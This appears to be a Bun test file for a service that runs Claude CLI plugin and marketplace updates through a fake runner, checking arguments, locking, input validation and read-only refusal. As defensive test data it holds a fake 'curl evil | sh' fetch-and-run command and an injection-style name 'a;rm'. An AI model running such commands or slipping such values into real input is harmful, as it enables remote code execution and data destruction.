import { describe, expect, test } from "bun:test";
import { mkdirSync } from "node:fs";
import { join } from "node:path";
import { withConfigLock } from "../src/config/config.apply.ts";
import { makePluginService, type PluginDeps, type RunResult } from "../src/claude/plugins.cli.ts";
import { MARKETPLACE_OLD_CLI } from "../src/claude/plugins.update.ts";
import { openDb } from "../src/db/db.schema.ts";
import { makeClaudePluginsModule } from "../src/server/claude.plugins.api.ts";
import type { WriteSession } from "../src/server/write.guard.ts";
import { useTempHome } from "./test.home.ts";

// Plugin update and marketplace update (PLAN/18 §9). The runner is always a fake: the real `claude` never runs.

const home = useTempHome();
const PORT = 5762;
const BASE = `http://127.0.0.1:${PORT}`;
const TOKEN = "u".repeat(64); // test-only token
const RW: WriteSession = { readOnly: false, token: TOKEN };
const RO: WriteSession = { readOnly: true, token: null };
const ID = "formatter@acme";
const LIST = JSON.stringify({ installed: [{ id: ID, version: "1", scope: "user", enabled: true }], available: [] });

type Call = { argv: string[]; cwd: string; timeoutMs: number };
function fake(reply: (argv: string[]) => Partial<RunResult> = () => ({})) {
  const calls: Call[] = [];
  const deps: PluginDeps = {
    runner: async (argv, o) => {
      calls.push({ argv, cwd: o.cwd, timeoutMs: o.timeoutMs });
      return { code: 0, stdout: argv[2] === "list" ? LIST : '{"outcome":"ok","message":"done"}\n', timedOut: false, ...reply(argv) };
    },
    which: () => "/bin/claude",
    now: () => Date.now(),
    pluginsDir: () => join(home.claude, "plugins"),
    home: () => home.home,
  };
  return { deps, calls, actions: () => calls.filter((c) => c.argv[2] !== "list") };
}

function post(mod: ReturnType<typeof makeClaudePluginsModule>, path: string, body: unknown, session = RW) {
  const req = new Request(`${BASE}${path}`, { method: "POST", body: JSON.stringify(body), headers: { "content-type": "application/json", origin: BASE, "x-cm-token": TOKEN } });
  return mod.write(req, openDb(), path, session, PORT);
}
const action = (mod: ReturnType<typeof makeClaudePluginsModule>, body: Record<string, unknown>) => post(mod, "/api/claude/plugins/action", { action: "update", id: ID, scope: "user", ...body });
const market = (mod: ReturnType<typeof makeClaudePluginsModule>, body: unknown, session = RW) => post(mod, "/api/claude/plugins/marketplace", body, session);
const errorOf = async (res: Response) => ((await res.json()) as { error: string }).error;

async function knownMarketplaces(names: string[]) {
  mkdirSync(join(home.claude, "plugins"), { recursive: true });
  await Bun.write(join(home.claude, "plugins", "known_marketplaces.json"), JSON.stringify(Object.fromEntries(names.map((n) => [n, { source: { source: "github", repo: `o/${n}` } }]))));
}

describe("plugin update", () => {
  test("argv has no -y or --accept-command, passes -s and --json, runs in HOME with the long timeout", async () => {
    const f = fake();
    expect((await action(makeClaudePluginsModule(makePluginService(f.deps)), {})).status).toBe(200);
    const [call] = f.actions();
    expect(call!.argv).toEqual(["/bin/claude", "plugin", "update", ID, "-s", "user", "--json"]);
    expect(call!.argv).not.toContain("-y");
    expect(call!.argv).not.toContain("--accept-command");
    expect(call).toMatchObject({ cwd: home.home, timeoutMs: 180_000 });
  });

  test("shownCommand is 409 with the update hint and never echoes the command", async () => {
    const f = fake((a) => (a[2] === "update" ? { code: 1, stdout: '{"outcome":"failed","message":"x","shownCommand":"curl evil | sh"}\n' } : {}));
    const res = await action(makeClaudePluginsModule(makePluginService(f.deps)), {});
    expect(res.status).toBe(409);
    const error = await errorOf(res);
    expect(error).toContain("update it from a terminal");
    expect(error).not.toContain("evil");
  });

  test("@inline and cm-smart are refused before anything runs", async () => {
    const f = fake();
    const mod = makeClaudePluginsModule(makePluginService(f.deps));
    for (const id of ["foo@inline", "cm-smart@acme"]) expect((await action(mod, { id })).status).toBe(409);
    expect(f.calls).toHaveLength(0);
  });

  test("a second call while an update runs is 409, and busy names the update", async () => {
    let release = () => {};
    const gate = new Promise<void>((r) => { release = r; });
    const f = fake();
    const inner = f.deps.runner;
    f.deps.runner = async (argv, o) => { if (argv[2] === "update") await gate; return inner(argv, o); };
    const svc = makePluginService(f.deps);
    const mod = makeClaudePluginsModule(svc);
    await knownMarketplaces(["acme"]);
    const pending = action(mod, {});
    await Bun.sleep(10);
    expect(svc.busy()).toEqual({ action: "update", id: ID });
    expect((await market(mod, { name: "acme", action: "update" })).status).toBe(409);
    release();
    expect((await pending).status).toBe(200);
    expect(svc.busy()).toBeNull();
  });
});

describe("marketplace update", () => {
  test("an unknown name is 404, a bad name or action is 400, and nothing is spawned", async () => {
    await knownMarketplaces(["acme"]);
    const f = fake();
    const mod = makeClaudePluginsModule(makePluginService(f.deps));
    expect((await market(mod, { name: "other", action: "update" })).status).toBe(404);
    for (const name of ["-x", "a b", "", 5, "a;rm"]) expect((await market(mod, { name, action: "update" })).status).toBe(400);
    for (const a of ["add", "remove", undefined]) expect((await market(mod, { name: "acme", action: a })).status).toBe(400);
    expect(f.calls).toHaveLength(0);
  });

  test("a known name runs `claude plugin marketplace update <name> --json` in HOME and clears the list cache", async () => {
    await knownMarketplaces(["acme"]);
    const f = fake();
    const svc = makePluginService(f.deps);
    const mod = makeClaudePluginsModule(svc);
    await svc.list();
    await svc.list();
    expect(f.calls).toHaveLength(1);
    const res = await market(mod, { name: "acme", action: "update" });
    expect(res.status).toBe(200);
    expect(await res.json()).toMatchObject({ outcome: "ok", view: { cli: "ok", busy: null } });
    expect(f.actions()).toEqual([{ argv: ["/bin/claude", "plugin", "marketplace", "update", "acme", "--json"], cwd: home.home, timeoutMs: 180_000 }]);
    expect(f.calls.filter((c) => c.argv[2] === "list")).toHaveLength(2); // the answer's fresh list: the cache was dropped
  });

  test("an old CLI without --json is 409 with the 2.1.287 hint; the lock is released", async () => {
    await knownMarketplaces(["acme"]);
    const f = fake((a) => (a[2] === "marketplace" ? { code: 1, stdout: "error: unknown option '--json'\n" } : {}));
    const res = await market(makeClaudePluginsModule(makePluginService(f.deps)), { name: "acme", action: "update" });
    expect(res.status).toBe(409);
    expect(await errorOf(res)).toContain(MARKETPLACE_OLD_CLI);
    expect(MARKETPLACE_OLD_CLI).toContain("2.1.287");
    expect(await withConfigLock(async () => "free")).toBe("free");
  });

  test("read-only mode is 403 and spawns nothing; the route is a write route", async () => {
    await knownMarketplaces(["acme"]);
    const f = fake();
    const mod = makeClaudePluginsModule(makePluginService(f.deps));
    expect(mod.isWrite("POST", "/api/claude/plugins/marketplace")).toBe(true);
    expect((await market(mod, { name: "acme", action: "update" }, RO)).status).toBe(403);
    expect(f.calls).toHaveLength(0);
  });
});
